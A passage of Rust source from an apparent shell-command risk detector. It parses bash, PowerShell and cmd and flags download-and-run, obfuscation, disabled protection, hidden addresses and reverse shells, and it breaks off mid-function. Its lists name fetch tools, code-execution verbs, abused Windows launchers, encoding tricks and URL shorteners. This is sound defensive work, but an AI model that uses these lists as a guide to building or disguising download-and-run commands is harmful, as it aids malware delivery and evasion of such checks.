//! Why a shell command is risky: it reads bash, PowerShell and cmd at once, and prose around a
//! command. That it finds nothing does not prove a command safe.

use std::collections::HashMap;

mod part;
mod script;

pub(crate) use part::risky_part;

const RUNS: &str = "downloads something and runs it";
const PROGRAM: &str = "downloads a program";
const HIDES: &str = "hides what it runs";
const UNPROTECTS: &str = "turns off protection";
const ADDRESS: &str = "hides its address";
const HANDS_OVER: &str = "hands a shell to another computer";

const FETCHERS: [&str; 16] = [
    "curl",
    "wget",
    "irm",
    "iwr",
    "invoke-webrequest",
    "invoke-restmethod",
    "start-bitstransfer",
    "bitsadmin",
    "certutil",
    "aria2c",
    "fetch",
    "lynx",
    "lwp-request",
    "urlopen",
    "file_get_contents",
    "getstringasync",
];
/// Parts of a word that fetch, as a method of an object with any name.
const FETCHING: [&str; 9] = [
    ".downloadstring",
    ".downloadfile",
    ".downloaddata",
    ".openread",
    ".getstringasync",
    ".urlopen",
    ".urlretrieve",
    "requests.get",
    "https.get",
];
const SHELLS: [&str; 10] = [
    "sh",
    "bash",
    "zsh",
    "dash",
    "ash",
    "ksh",
    "fish",
    "powershell",
    "pwsh",
    "cmd",
];
const INTERPRETERS: [&str; 9] = [
    "python",
    "py",
    "node",
    "bun",
    "deno",
    "perl",
    "ruby",
    "php",
    "osascript",
];
const RUN_TEXT: [&str; 4] = ["iex", "invoke-expression", "eval", "exec"];
/// Programs that run what an address leads to.
const RUN_ADDRESSES: [&str; 9] = [
    "mshta",
    "rundll32",
    "regsvr32",
    "msiexec",
    "installutil",
    "wmic",
    "wscript",
    "cscript",
    "deno",
];
const STARTERS: [&str; 21] = [
    "start",
    "start-process",
    "saps",
    "call",
    "source",
    "msiexec",
    "rundll32",
    "regsvr32",
    "wscript",
    "cscript",
    "mshta",
    "explorer",
    "ii",
    "invoke-item",
    "open",
    "xdg-open",
    "installer",
    "sudo",
    "run",
    "launch",
    "execute",
];
/// These only pass text on, so a command in their words is talk.
const SPEAKERS: [&str; 18] = [
    "grep",
    "egrep",
    "fgrep",
    "rg",
    "ag",
    "ack",
    "findstr",
    "select-string",
    "sls",
    "echo",
    "printf",
    "write-host",
    "write-output",
    "git",
    "gh",
    "sed",
    "jq",
    "rem",
];
const PREFIXES: [&str; 11] = [
    "sudo", "doas", "env", "nohup", "exec", "command", "time", "xargs", "busybox", "call", ".",
];
const PROGRAM_FILES: [&str; 20] = [
    "exe", "msi", "ps1", "psm1", "bat", "cmd", "sh", "scr", "vbs", "vbe", "wsf", "hta", "dll",
    "lnk", "pif", "cpl", "msix", "appx", "command", "run",
];
const SCRIPT_FILES: [&str; 6] = ["js", "jse", "py", "pl", "rb", "mjs"];
/// Endings that make a word a file name and not the name of a computer.
const PLAIN_FILES: [&str; 16] = [
    "json", "txt", "md", "html", "htm", "log", "xml", "yml", "yaml", "toml", "zip", "csv", "png",
    "gz", "lock", "rs",
];
const VEILS: [&str; 19] = [
    "frombase64string",
    "b64decode",
    "atob",
    "fromcharcode",
    "[char]",
    "[char[]]",
    "decode_base64",
    "unhexlify",
    "fromhex",
    "-bxor",
    "gzipstream",
    "deflatestream",
    "[array]::reverse",
    "righttoleft",
    "[::-1]",
    "comspec[",
    "pshome[",
    "shellid[",
    "[-1..-",
];
const SHORTENERS: [&str; 16] = [
    "bit.ly",
    "tinyurl.com",
    "t.co",
    "is.gd",
    "v.gd",
    "goo.gl",
    "cutt.ly",
    "rb.gy",
    "shorturl.at",
    "ow.ly",
    "buff.ly",
    "tiny.cc",
    "t.ly",
    "rebrand.ly",
    "s.id",
    "da.gd",
];

/// These keep a text made of brackets, quotes or file names from costing more than its length.
const MAX_NESTED: usize = 16;
const MAX_QUOTED: usize = 6;
const MAX_BODIES: usize = 20;
const MAX_FILES: usize = 50;

/// Why a command is risky, each to be read after "This command …".
pub(crate) fn risky(command: &str) -> Vec<&'static str> {
    let mut study = Study::default();
    study.run(&lex(command), &Flow::default(), 0, true);
    study.reasons()
}

#[derive(Clone, Copy, PartialEq)]
enum Open {
    Round,
    Dollar,
    Process,
    Brace,
    Tick,
}

struct Sub {
    open: Open,
    /// It stands where a command starts.
    leads: bool,
    /// It goes on from a word with no space between, as in `a$(…)`.
    glued: bool,
    inside: Vec<Segment>,
}

#[derive(Default)]
struct Word {
    raw: String,
    /// `raw` in lower case, byte for byte as long.
    text: String,
    quoted: bool,
    /// Where quotes, carets and the like split what is now one word.
    cuts: Vec<usize>,
    subs: Vec<Sub>,
    comma: bool,
    /// It goes on from a `$(…)` with no space between.
    glued: bool,
}

enum Item {
    Word(Word),
    Group(Sub),
    /// The text after `<<EOF`.
    Body(Body),
}

#[derive(Clone, Default)]
struct Body {
    text: String,
    /// The shell fills in `$(…)` and the like, as the name after `<<` has no quotes.
    expands: bool,
}

/// One command between separators.
#[derive(Default)]
struct Segment {
    items: Vec<Item>,
    piped: bool,
    called: bool,
    sets: Option<String>,
    /// `NAME= command`, which sets nothing.
    sets_empty: bool,
}

#[derive(Default)]
struct Frame {
    open: Option<Open>,
    leads: bool,
    done: Vec<Segment>,
    now: Segment,
    word: Option<Word>,
    in_quotes: bool,
    /// A bracket ended right before.
    after_sub: bool,
}

impl Word {
    fn push(&mut self, c: char) {
        self.raw.push(c);
        self.text.push(c.to_ascii_lowercase());
    }

    fn cut(&mut self) {
        self.cuts.push(self.text.len());
    }

    fn clear(&mut self) {
        self.raw.clear();
        self.text.clear();
        self.cuts.clear();
    }

    fn finish(mut self) -> Self {
        let text = &self.text;
        self.cuts.retain(|&at| {
            let before = text[..at].chars().next_back();
            let after = text[at..].chars().next();
            before.is_some_and(char::is_alphanumeric) && after.is_some_and(char::is_alphanumeric)
        });
        let is_split = !self.quoted
            && !text.starts_with('\\')
            && text.contains('\\')
            && !text.contains([':', '/'])
            && !is_known(name_of(text))
            && is_known(&text.replace('\\', ""));
        if is_split {
            self.raw = self.raw.replace('\\', "");
            self.text = self.text.replace('\\', "");
            self.cuts = vec![1];
        }
        self
    }
}

impl Frame {
    fn within(open: Open, leads: bool) -> Self {
        Self {
            open: Some(open),
            leads,
            ..Self::default()
        }
    }

    fn word(&mut self) -> &mut Word {
        let glued = std::mem::take(&mut self.after_sub);
        self.word.get_or_insert_with(|| Word {
            glued,
            ..Word::default()
        })
    }

    fn cut(&mut self) {
        if let Some(word) = &mut self.word {
            word.cut();
        }
    }

    fn ends_with(&self, end: &[char]) -> bool {
        let word = self.word.as_ref();
        word.is_some_and(|word| word.text.ends_with(end))
    }

    fn end_word(&mut self) {
        if let Some(word) = self.word.take() {
            self.now.items.push(Item::Word(word.finish()));
        }
    }

    fn end_segment(&mut self, piped: bool, called: bool) {
        self.end_word();
        self.after_sub = false;
        let is_empty = self.now.items.is_empty() && self.now.sets.is_none();
        // A pipe may end a line or start one.
        let piped = piped || (is_empty && self.now.piped);
        if !is_empty {
            self.done.push(std::mem::take(&mut self.now));
        }
        self.now.piped = piped;
        self.now.called = called;
    }

    fn mark(&mut self, mark: &str) {
        self.end_word();
        self.now.items.push(Item::Word(Word {
            raw: mark.into(),
            text: mark.into(),
            ..Word::default()
        }));
    }

    fn add(&mut self, mut sub: Sub) {
        sub.glued = self.word.is_some() || self.after_sub;
        if self.in_quotes {
            let word = self.word();
            word.push(' ');
            word.subs.push(sub);
        } else {
            self.end_word();
            self.now.items.push(Item::Group(sub));
            self.after_sub = true;
        }
    }

    fn leads(&self) -> bool {
        match &self.word {
            Some(word) if self.in_quotes => {
                let before = word.text.trim_end_matches([' ', '\t']);
                before.is_empty() || before.ends_with([';', '|', '&', '(', '{', '\n'])
            }
            _ => self.now.items.is_empty(),
        }
    }

    fn open_quote(&mut self) {
        let word = self.word();
        // Python's f"…", r"…" and the like.
        if !word.quoted && matches!(word.text.as_str(), "f" | "r" | "b" | "u") {
            word.clear();
        }
        word.quoted = true;
        word.cut();
    }

    fn assigns(&mut self) -> bool {
        let is_name = |text: &str| {
            let name = text.trim_start_matches('$').trim_end_matches('+');
            let name = name.rsplit(':').next().unwrap_or(name);
            !name.is_empty() && name.chars().all(|c| c.is_alphanumeric() || c == '_')
        };
        let word = match (&self.word, self.now.items.as_slice()) {
            (Some(word), []) if !word.quoted => word,
            (None, [Item::Word(word)]) if word.text.starts_with('$') => word,
            _ => return false,
        };
        if self.now.sets.is_some() || !is_name(&word.text) {
            return false;
        }
        self.now.sets = Some(word.text.trim_end_matches('+').into());
        self.word = None;
        self.now.items.clear();
        true
    }
}

/// PowerShell takes typographic dashes and quotes for plain ones.
fn plain(c: char) -> char {
    match c {
        '\u{2010}'..='\u{2015}' | '\u{2212}' => '-',
        '\u{201c}'..='\u{201f}' => '"',
        '\u{2018}'..='\u{201b}' => '\'',
        '\r' => '\n',
        _ => c,
    }
}

pub(crate) fn is_invisible(c: char) -> bool {
    matches!(c,
        '\u{ad}' | '\u{34f}' | '\u{61c}' | '\u{115f}'..='\u{1160}' | '\u{17b4}'..='\u{17b5}'
        | '\u{180b}'..='\u{180f}' | '\u{3164}' | '\u{ffa0}' | '\u{fe00}'..='\u{fe0f}'
        | '\u{e0000}'..='\u{e01ef}' | '\u{200b}'..='\u{200f}' | '\u{202a}'..='\u{202e}'
        | '\u{2060}'..='\u{206f}' | '\u{feff}')
}

fn lex(text: &str) -> Vec<Segment> {
    let own: Vec<char> = text.replace("\r\n", "\n").chars().collect();
    let chars: Vec<char> = own.iter().copied().map(plain).collect();
    let last = |wanted: char| chars.iter().rposition(|&c| c == wanted).unwrap_or(0);
    let (last_single, last_double, last_tick) = (last('\''), last('"'), last('`'));
    let mut stack = vec![Frame::default()];
    let mut bodies = 0;
    let mut resume = None;
    let mut at = 0;
    while let Some(&c) = chars.get(at) {
        let next = chars.get(at + 1).copied().unwrap_or('\n');
        let is_deep = stack.len() >= MAX_NESTED;
        let top = stack.len() - 1;
        let frame = &mut stack[top];
        at += 1;
        if is_invisible(c) {
            frame.cut();
            continue;
        }
        if c == '`' {
            let is_glued = at >= 2 && chars[at - 2].is_alphanumeric();
            let close = (at <= last_tick && !is_glued)
                .then(|| chars[at..].iter().position(|&c| c == '`'))
                .flatten()
                .map(|length| at + length)
                .filter(|&close| {
                    let after = chars.get(close + 1).copied().unwrap_or(' ');
                    close > at
                        && !after.is_alphanumeric()
                        && !chars[at..close].contains(&'\n')
                        && (!frame.in_quotes || chars[at..close].contains(&' '))
                });
            if let Some(close) = close {
                let inside: String = chars[at..close].iter().collect();
                let leads = frame.leads();
                frame.add(Sub {
                    open: Open::Tick,
                    leads,
                    glued: false,
                    inside: lex(&inside),
                });
                at = close + 1;
            } else if frame.in_quotes && matches!(next, 'n' | 'r' | 't' | '0' | '"' | '$') {
                frame.word().push(if next == '"' { '"' } else { ' ' });
                at += 1;
            } else if next == '\n' {
                frame.end_word();
                at += 1;
            } else {
                frame.cut();
            }
            continue;
        }
        if c == '\\' && next == '\n' {
            frame.cut();
            at += 1;
            continue;
        }
        if c == '$' && next == '(' && !is_deep {
            let leads = frame.leads();
            stack.push(Frame::within(Open::Dollar, leads));
            at += 1;
            continue;
        }
        if frame.in_quotes {
            match c {
                '"' if next == '"' => {
                    frame.cut();
                    at += 1;
                }
                '"' => {
                    frame.in_quotes = false;
                    frame.cut();
                    at = joined(&chars, at, frame);
                }
                '\\' if next == '"' => {
                    frame.word().push('"');
                    at += 1;
                }
                _ => frame.word().push(c),
            }
            continue;
        }
        let word = frame.word.as_ref();
        let in_address = matches!(c, '&' | ',')
            && !next.is_whitespace()
            && word.is_some_and(|word| !word.quoted && word.text.contains("://"));
        match c {
            '\n' => {
                frame.end_segment(false, false);
                at = resume.take().unwrap_or(at);
            }
            c if c.is_whitespace() => {
                frame.end_word();
                frame.after_sub = false;
            }
            '^' if next == '\n' => at += 1,
            '^' => frame.cut(),
            '\'' if at <= last_single => {
                // An apostrophe inside a word is one, unless the quote also ends inside the word.
                let is_glued = at >= 2
                    && chars[at - 2].is_alphanumeric()
                    && word.is_some_and(|word| !word.text.starts_with('-'));
                let ends = |c: &char| *c == '\'' || (is_glued && c.is_whitespace());
                let close = chars[at..].iter().position(ends).map(|length| at + length);
                let Some(close) = close.filter(|&close| chars[close] == '\'') else {
                    frame.word().push('\'');
                    continue;
                };
                frame.open_quote();
                let word = frame.word();
                let inside: String = chars[at..close].iter().collect();
                let shown = (word.text == "$").then(|| unescaped(&inside)).flatten();
                if word.text == "$" {
                    word.clear();
                }
                for c in shown.as_ref().unwrap_or(&inside).chars() {
                    word.push(c);
                }
                if shown.is_some() {
                    let first = word.text.chars().next().map_or(0, char::len_utf8);
                    word.cuts.push(first);
                }
                word.cut();
                at = joined(&chars, close + 1, frame);
            }
            '"' if at <= last_double => {
                frame.open_quote();
                frame.in_quotes = true;
            }
            '(' if !is_deep => {
                frame.end_word();
                let leads = frame.leads();
                stack.push(Frame::within(Open::Round, leads));
            }
            '{' if frame.ends_with(&['$']) => {
                while let Some(&c) = chars.get(at)
                    && (c.is_alphanumeric() || matches!(c, '_' | ':'))
                {
                    frame.word().push(c);
                    at += 1;
                }
                at += usize::from(chars.get(at) == Some(&'}'));
            }
            '{' if !is_deep => {
                frame.end_word();
                stack.push(Frame::within(Open::Brace, false));
            }
            ')' | '}' => close(&mut stack, c),
            '(' | '{' => frame.end_word(),
            ';' => frame.end_segment(false, false),
            '|' => {
                frame.end_segment(next != '|', false);
                at += usize::from(matches!(next, '|' | '&'));
            }
            '&' if next == '&' => {
                frame.end_segment(false, false);
                at += 1;
            }
            '&' if next == '>' || (at >= 2 && chars[at - 2] == '>') => {}
            '&' if in_address => frame.word().push(c),
            '&' => {
                // After a pipe, `&` calls what follows and does not end the pipe.
                let piped = frame.now.piped && frame.now.items.is_empty() && frame.word.is_none();
                frame.end_segment(piped, true);
            }
            '<' if next == '(' && !is_deep => {
                frame.end_word();
                stack.push(Frame::within(Open::Process, false));
                at += 1;
            }
            '<' if next == '<' && chars.get(at + 1) == Some(&'<') => {
                frame.mark("<<<");
                at += 2;
            }
            '<' if next == '<' => {
                frame.end_word();
                at += 1;
                if bodies < MAX_BODIES {
                    bodies += 1;
                    if let Some((body, line_goes_on, after)) = here_document(&chars, &own, at) {
                        frame.now.items.push(Item::Body(body));
                        at = line_goes_on;
                        resume = Some(after);
                    }
                }
            }
            '<' => frame.mark("<"),
            '>' if frame.ends_with(&['=', '-']) => frame.word().push(c),
            '>' => {
                // The `2` of `2>file`, which leaves the output itself where it goes.
                let is_errors = word.is_some_and(|word| word.text == "2");
                if word.is_some_and(|word| word.text.len() == 1) {
                    frame.word = None;
                }
                frame.mark(if is_errors { "2>" } else { ">" });
                at += usize::from(next == '>');
            }
            ',' if in_address => frame.word().push(c),
            ',' => {
                if let Some(word) = &mut frame.word {
                    word.comma = !next.is_whitespace();
                }
                frame.end_word();
            }
            '=' if next != '=' && frame.assigns() => {
                frame.now.sets_empty = matches!(next, ' ' | '\t');
            }
            _ => frame.word().push(c),
        }
    }
    while stack.len() > 1 {
        fold(&mut stack);
    }
    let mut frame = stack.pop().unwrap_or_default();
    frame.end_segment(false, false);
    frame.done
}

/// Goes on with the same word at `'i' + 'ex'`.
fn joined(chars: &[char], at: usize, frame: &mut Frame) -> usize {
    let skip = |at: usize| {
        let blank = chars[at..].iter().take_while(|&&c| c == ' ').count();
        at + blank
    };
    let plus = skip(at);
    if chars.get(plus) != Some(&'+') {
        return at;
    }
    let quote = skip(plus + 1);
    match chars.get(quote) {
        Some('"') => {
            frame.in_quotes = true;
            quote + 1
        }
        Some('\'') => quote,
        _ => at,
    }
}

/// `\x63\x75` and `\143` as the letters they stand for.
fn unescaped(text: &str) -> Option<String> {
    let mut out = String::new();
    let mut found = false;
    let mut rest = text;
    while let Some(c) = rest.chars().next() {
        let (digits, radix, longest) = match rest.strip_prefix("\\x") {
            Some(digits) => (digits, 16, 2),
            None => (rest.strip_prefix('\\').unwrap_or(""), 8, 3),
        };
        let is_digit = |c: &char| c.is_digit(radix);
        let length = digits.chars().take(longest).take_while(is_digit).count();
        let code = u32::from_str_radix(&digits[..length], radix).ok();
        if let Some(c) = code.and_then(char::from_u32) {
            out.push(c);
            found = true;
            rest = &digits[length..];
        } else {
            out.push(c);
            rest = &rest[c.len_utf8()..];
        }
    }
    found.then_some(out)
}

/// The text after `<<EOF` as it was written in `own`, where the line itself goes on, and where the
/// text ends.
fn here_document(chars: &[char], own: &[char], start: usize) -> Option<(Body, usize, usize)> {
    let mut at = start + usize::from(chars.get(start) == Some(&'-'));
    while matches!(chars.get(at), Some(' ' | '\'' | '"')) {
        at += 1;
    }
    let is_name = |c: &&char| c.is_ascii_alphanumeric() || **c == '_';
    let length = chars.get(at..)?.iter().take_while(is_name).count();
    if length == 0 {
        return None;
    }
    let name = &chars[at..at + length];
    let expands = !matches!(chars[at - 1], '\'' | '"');
    at += length;
    at += usize::from(matches!(chars.get(at), Some('\'' | '"')));
    let from = at + chars[at..].iter().position(|&c| c == '\n')? + 1;
    let mut line = from;
    for text in chars[from..].split(|&c| c == '\n') {
        let indent = text.iter().take_while(|c| c.is_whitespace()).count();
        let rest = text[indent..].strip_prefix(name);
        if rest.is_some_and(|rest| !rest.iter().any(char::is_ascii_alphanumeric)) {
            let text = own[from..line].iter().collect();
            return Some((Body { text, expands }, at, line + indent + length));
        }
        line += text.len() + 1;
    }
    None
}

fn close(stack: &mut Vec<Frame>, c: char) {
    let matches = |frame: &Frame| match frame.open {
        Some(Open::Brace) => c == '}',
        Some(_) => c == ')',
        None => false,
    };
    // Nothing is closed across a quote that is still open.
    let mut open = stack.iter().rev().take_while(|frame| !frame.in_quotes);
    if let Some(depth) = open.position(matches) {
        for _ in 0..=depth {
            fold(stack);
        }
    } else if let Some(frame) = stack.last_mut() {
        frame.end_word();
    }
}

fn fold(stack: &mut Vec<Frame>) {
    let Some(mut frame) = stack.pop() else { return };
    frame.end_segment(false, false);
    if let (Some(open), Some(parent)) = (frame.open, stack.last_mut()) {
        parent.add(Sub {
            open,
            leads: frame.leads,
            glued: false,
            inside: frame.done,
        });
    }
}

/// The program a word names: no folder, no `.exe`, no full stop of a sentence.
fn name_of(text: &str) -> &str {
    if text == "." {
        return text;
    }
    if text.contains("://") {
        return "";
    }
    let text = text.trim_end_matches(['.', ',', ':', '!', '?']);
    let name = text.rsplit(['/', '\\']).next().unwrap_or(text);
    let name = name.trim_start_matches('@');
    let name = name.strip_suffix(".exe").unwrap_or(name);
    match name.strip_prefix("python") {
        Some(rest) if rest.chars().all(|c| c.is_ascii_digit() || c == '.') => "python",
        _ => name,
    }
}

fn is_known(name: &str) -> bool {
    FETCHERS.contains(&name)
        || SHELLS.contains(&name)
        || RUN_TEXT.contains(&name)
        || RUN_ADDRESSES.contains(&name)
        || INTERPRETERS.contains(&name)
}

fn file_of(text: &str) -> &str {
    let text = text.split(['?', '#']).next().unwrap_or(text);
    let text = text.trim_end_matches(['.', ',', ':', ')']);
    text.rsplit(['/', '\\']).next().unwrap_or(text)
}

fn ending(text: &str) -> &str {
    file_of(text)
        .rsplit_once('.')
        .map_or("", |(_, ending)| ending)
}

fn is_program(text: &str) -> bool {
    PROGRAM_FILES.contains(&ending(text))
}

pub(super) fn after_scheme(address: &str) -> &str {
    address.split_once("://").map_or(address, |(_, rest)| rest)
}

/// The path of an address, so that the end of its host is not taken for a file's.
fn path_of(address: &str) -> &str {
    let rest = after_scheme(address).split_once('/');
    rest.map_or("", |(_, path)| path)
}

/// Who and where: the part before the path, split at its last `@`.
pub(super) fn authority(address: &str) -> (&str, &str) {
    let rest = after_scheme(address);
    let all = rest.split(['/', '?', '#', '\\']).next().unwrap_or(rest);
    let (user, host) = all.rsplit_once('@').unwrap_or(("", all));
    (user, host.split(':').next().unwrap_or(host))
}

fn is_address(text: &str) -> bool {
    if let Some((scheme, rest)) = text.split_once("://") {
        return (scheme.ends_with("http") || scheme.ends_with("https") || scheme.ends_with("ftp"))
            && rest.starts_with(|c: char| c.is_alphanumeric() || matches!(c, '$' | '%' | '['));
    }
    if text.starts_with(['-', '.', '/', '\\']) {
        return false;
    }
    let (_, host) = authority(text);
    let Some((before, last)) = host.rsplit_once('.') else {
        return host == "localhost";
    };
    let is_label =
        |label: &str| !label.is_empty() && label.chars().all(|c| c.is_alphanumeric() || c == '-');
    let is_number = |part: &str| part.parse::<u8>().is_ok();
    let is_ip = host.split('.').count() == 4 && host.split('.').all(is_number);
    let is_file = [&PLAIN_FILES[..], &PROGRAM_FILES, &SCRIPT_FILES]
        .iter()
        .any(|endings| endings.contains(&last));
    let is_name = last.len() >= 2 && last.chars().all(char::is_alphabetic) && !is_file;
    before.split('.').all(is_label) && (is_ip || is_name)
}

/// An address nobody can read: a computer as a number, or a well-known name put before the real
/// one with an `@`.
fn is_odd(address: &str) -> bool {
    let (user, host) = authority(address);
    if user.contains('.') {
        return true;
    }
    let parts: Vec<&str> = host.split('.').collect();
    let is_number = |part: &&str| {
        let (digits, radix) = match part.strip_prefix("0x") {
            Some(digits) => (digits, 16),
            None => (*part, 10),
        };
        !digits.is_empty() && digits.chars().all(|c| c.is_digit(radix))
    };
    let is_coded = |part: &&str| part.len() > 1 && part.starts_with('0');
    let is_escaped = host.split('%').skip(1).any(|part| {
        let mut chars = part.chars();
        chars.next().is_some_and(|c| c.is_ascii_digit())
            && chars.next().is_some_and(|c| c.is_ascii_hexdigit())
    });
    is_escaped || (parts.iter().all(is_number) && (parts.len() < 4 || parts.iter().any(is_coded)))
}

/// The names in `$name` and `%name%`.
fn variables(text: &str) -> impl Iterator<Item = &str> {
    text.split(['$', '%'])
        .skip(1)
        .map(|rest| {
            let end = rest.find(|c: char| !(c.is_alphanumeric() || c == '_'));
            &rest[..end.unwrap_or(rest.len())]
        })
        .filter(|name| !name.is_empty())
}

fn is_variable(text: &str) -> bool {
    text.starts_with(['$', '%'])
}

fn is_flag(text: &str) -> bool {
    text.starts_with('-') || (text.starts_with('/') && text.len() <= 3)
}

/// The word an item is, also one in brackets of its own, as in `&('iex')`.
fn word_of(item: &Item) -> Option<&Word> {
    match item {
        Item::Word(word) => Some(word),
        Item::Group(sub) if sub.open == Open::Round => match sub.inside.as_slice() {
            [segment] if segment.sets.is_none() => match segment.items.as_slice() {
                [Item::Word(word)] => Some(word),
                _ => None,
            },
            _ => None,
        },
        _ => None,
    }
}

fn flatten<'a>(items: &'a [Item], out: &mut Vec<&'a Word>) {
    for item in items {
        match item {
            Item::Word(word) => out.push(word),
            Item::Group(sub) => {
                for segment in &sub.inside {
                    flatten(&segment.items, out);
                }
            }
            Item::Body(_) => {}
        }
    }
}

fn text_at<'a>(words: &[Option<&'a Word>], at: usize) -> &'a str {
    let word = words.get(at).copied().flatten();
    word.map_or("", |word| word.text.as_str())
}

/// Where the command itself starts, after a prompt and after `sudo` and the like.
fn first_word(words: &[Option<&Word>]) -> usize {
    let text = |at: usize| text_at(words, at);
    let mut at = 0;
    if text(0) == "ps" {
        at = (1..4).find(|&at| text(at) == ">").map_or(0, |at| at + 1);
    }
    while matches!(text(at), "$" | ">" | "#" | "%" | "*" | "-" | "+") {
        at += 1;
    }
    let mut is_after_prefix = false;
    while at + 1 < words.len()
        && (PREFIXES.contains(&name_of(text(at)))
            || (is_after_prefix && (text(at).starts_with('-') || text(at).contains('='))))
    {
        is_after_prefix = true;
        at += 1;
    }
    at
}

/// Whether a shell or interpreter at the end of a pipe runs what it is given.
fn takes_code(name: &str, after: &[Option<&Word>]) -> bool {
    let is_posix = SHELLS.contains(&name) && !matches!(name, "powershell" | "pwsh" | "cmd");
    let mut words = after.iter();
    while let Some(word) = words.next() {
        let Some(word) = word else { return true };
        let text = word.text.as_str();
        match text {
            "-" | "-s" | ">" | "<" => return true,
            "/c" | "/k" | "-file" | "-f" => return false,
            // Only checks how it is written.
            "-n" if is_posix => return false,
            "-x" | "-w" if matches!(name, "python" | "py") => {
                words.next();
                continue;
            }
            _ => {}
        }
        let Some(flag) = text.strip_prefix('-') else {
            return !(word.quoted || text.contains(['.', '/', '\\', '$', '%']));
        };
        let has_own_code = if INTERPRETERS.contains(&name) {
            flag == "-eval" || flag.ends_with(['c', 'e', 'm', 'r', 'p', 'n'])
        } else {
            flag == "command" || (flag.len() <= 3 && flag.ends_with('c'))
        };
        let last = after.last().copied().flatten();
        if has_own_code && last.is_none_or(|last| last.text != "-") {
            return false;
        }
    }
    true
}

/// Code for `python -c`, `node -e` and the like that fetches and then runs what came.
fn code_fetches_and_runs(code: &str) -> bool {
    let fetches = [
        "urlopen",
        "urllib",
        "requests.get",
        "httpx",
        "fetch(",
        "http').get",
        "https').get",
        "http\").get",
        "https\").get",
        "http.get",
        "https.get",
        "axios",
        "lwp",
        "get(",
        "get \"",
        "file_get_contents",
        "open-uri",
        "net::http",
    ];
    let runs = [
        "exec(",
        "eval(",
        "eval ",
        "(eval)",
        "os.system",
        "subprocess",
        "popen",
        "child_process",
        "execsync",
        "new function",
        "system(",
        "runinthiscontext",
    ];
    code.contains("://")
        && fetches.iter().any(|sign| code.contains(sign))
        && runs.iter().any(|sign| code.contains(sign))
}

/// What a command hands on to the next.
#[derive(Default)]
struct Flow {
    fetched: bool,
    veiled: bool,
    /// Turned into Base64 by the command itself, so what it was stands there to be read.
    encoded: bool,
    address: bool,
    shell: bool,
    said: Option<Body>,
}

impl Flow {
    fn add(&mut self, other: &Flow) {
        self.fetched |= other.fetched;
        self.veiled |= other.veiled;
        self.encoded |= other.encoded;
        self.address |= other.address;
    }

    /// Without what was said, which may be long.
    fn quiet(&self) -> Flow {
        Flow {
            fetched: self.fetched,
            veiled: self.veiled,
            encoded: self.encoded,
            shell: self.shell,
            ..Flow::default()
        }
    }
}

struct Value {
    flow: Flow,
    text: String,
    by_shell: bool,
}

/// One command and what the steps of the study share about it.
struct Command<'a> {
    items: &'a [Item],
    words: Vec<Option<&'a Word>>,
    /// The words that can name a program, by their place.
    names: Vec<(usize, &'a str)>,
    first: usize,
    name: &'a str,
    called: bool,
    piped: bool,
}

impl<'a> Command<'a> {
    fn new(items: &'a [Item], segment: &Segment) -> Self {
        let words: Vec<Option<&Word>> = items.iter().map(word_of).collect();
        let first = first_word(&words);
        let names = words.iter().enumerate().filter_map(|(at, word)| {
            let word = (*word)?;
            let names = !word.quoted || !word.cuts.is_empty() || at == first;
            (names && !word.text.contains(' ')).then(|| (at, name_of(&word.text)))
        });
        Self {
            names: names.collect(),
            name: name_of(text_at(&words, first)),
            items,
            first,
            words,
            called: segment.called,
            piped: segment.piped,
        }
    }

    fn known(&self) -> impl Iterator<Item = &'a Word> {
        self.words.iter().copied().flatten()
    }

    fn after(&self, at: usize) -> impl Iterator<Item = &'a Word> {
        self.words.iter().skip(at + 1).copied().flatten()
    }

    fn has(&self, wanted: &[&str]) -> bool {
        self.names.iter().any(|(_, name)| wanted.contains(name))
    }

    fn says(&self, wanted: &[&str]) -> bool {
        self.known()
            .any(|word| wanted.contains(&word.text.as_str()))
    }

    fn holds(&self, part: &str) -> bool {
        self.known().any(|word| word.text.contains(part))
    }

    fn speaks(&self) -> bool {
        SPEAKERS.contains(&self.name)
    }

    fn is_shell(&self) -> bool {
        SHELLS.contains(&self.name)
    }
}

#[derive(Default)]
struct Study {
    runs: bool,
    program: bool,
    hides: bool,
    unprotects: bool,
    hands_over: bool,
    fetches: bool,
    odd_address: bool,
    short_address: bool,
    bypass: bool,
    temp_script: bool,
    socket: bool,
    runs_text: bool,
    unpacked: bool,
    values: HashMap<String, Value>,
    files: Vec<String>,
    /// What is read now is a script for an interpreter.
    in_script: bool,
    /// A text in such a script, which can as well be code of another language that it edits.
    in_text: bool,
    /// What a regular expression is made of.
    in_pattern: bool,
}

impl Study {
    fn reasons(&self) -> Vec<&'static str> {
        let took_part = self.runs || self.program || self.hides;
        let bypassed = self.bypass && (took_part || self.temp_script);
        let odd = self.odd_address && (self.fetches || took_part);
        let short = self.short_address && took_part;
        let socket = self.socket && self.runs_text;
        [
            (RUNS, self.runs),
            (PROGRAM, self.program && !self.runs),
            (HIDES, self.hides),
            (UNPROTECTS, self.unprotects || bypassed),
            (ADDRESS, odd || short),
            (HANDS_OVER, self.hands_over || socket),
        ]
        .into_iter()
        .filter_map(|(reason, found)| found.then_some(reason))
        .collect()
    }

    /// `sure` says that this is a command for certain and not a text that may hold one.
    fn run(&mut self, segments: &[Segment], input: &Flow, depth: usize, sure: bool) -> Flow {
        let mut out = Flow::default();
        let mut pipe = input.quiet();
        for (at, segment) in segments.iter().enumerate() {
            if !segment.piped && at > 0 {
                out.add(&pipe);
                pipe = input.quiet();
            }
            pipe = self.segment(segment, pipe, depth, sure);
        }
        out.add(&pipe);
        out.said = pipe.said;
        out
    }

    fn segment(&mut self, segment: &Segment, stdin: Flow, depth: usize, sure: bool) -> Flow {
        let Some(name) = &segment.sets else {
            return self.command(&segment.items, segment, stdin, depth, sure);
        };
        // `NAME=value command` sets a variable for that command only.
        let by_shell = !name.starts_with('$');
        let length = segment.items.len();
        let is_prefix = by_shell && !self.in_script;
        let glued = |item: &&Item| match item {
            Item::Word(word) => word.glued,
            Item::Group(sub) => sub.glued,
            Item::Body(_) => false,
        };
        let split = match is_prefix {
            true if segment.sets_empty => 0,
            true => {
                let more = segment.items.iter().skip(1).take_while(glued).count();
                length.min(1 + more)
            }
            false => length,
        };
        let (value, rest) = segment.items.split_at(split);
        let flow = self.command(value, segment, stdin, depth, false).quiet();
        let text = value.first().and_then(word_of);
        let text = text.map_or("", |word| word.text.as_str());
        let known = Value {
            flow,
            text: text.chars().take(300).collect(),
            by_shell,
        };
        let name = name.rsplit([':', '$']).next().unwrap_or(name);
        self.values.insert(name.into(), known);
        if rest.is_empty() {
            return Flow::default();
        }
        self.command(rest, segment, Flow::default(), depth, sure)
    }

    fn nested(&mut self, code: &str, input: &Flow, depth: usize, sure: bool) -> Flow {
